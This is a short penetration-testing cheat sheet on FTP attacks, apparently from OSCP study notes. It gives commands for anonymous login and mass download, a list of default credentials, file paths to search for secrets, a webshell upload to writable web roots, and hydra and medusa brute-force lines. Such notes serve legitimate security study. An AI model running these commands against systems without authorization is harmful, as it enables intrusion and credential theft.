# FTP Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Anonymous login | nothing | read (and sometimes write) files |
| 2 | Default credentials | nothing | authenticated access |
| 3 | Readable root → credentials | nothing | creds, configs, keys |
| 4 | Writable root → webshell | anonymous or low-priv creds | code execution |
| 5 | Brute force | user list | valid creds |

## 1. Anonymous login

```shell
ftp <ip>                                  # username=anonymous, empty password
```

```shell
wget -m --no-passive ftp://anonymous:anonymous@<ip>   # download everything
```

## 2. Default credentials

```text
anonymous:anonymous
root:root
root:toor
admin:admin
admin:password
ftp:ftp
```

## 3. Readable root → credentials

Look for configs, backups, `.ssh` keys, web sources, database dumps.

**Linux**

```text
/var/ftp/
/srv/ftp/
/home/ftp/
/var/www/html
/usr/share/nginx/html
~/home
```

**Windows**

```text
C:\inetpub\ftproot\
C:\inetpub\wwwroot\
C:\ProgramData\FileZilla Server\ftproot\
C:\FTP\
C:\FTPRoot\
```

## 4. Writable root → webshell

If the FTP root is also a web root, upload a shell and browse to it.

```shell
ftp <ip>
put shell.php
```

> Check `anon_upload_enable` and `write_enable` in the banner or in `/etc/vsftpd.conf`.

## 5. Brute force

Do not brute-force at random: get users from SMTP/SMB/web first.

```shell
hydra -L <user.list> -P <pass.list> ftp://<ip>
medusa -U <user.list> -P <pass.list> -h <ip> -M ftp -t <thread>
```

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/21 FTP/FTP|FTP]] — main note
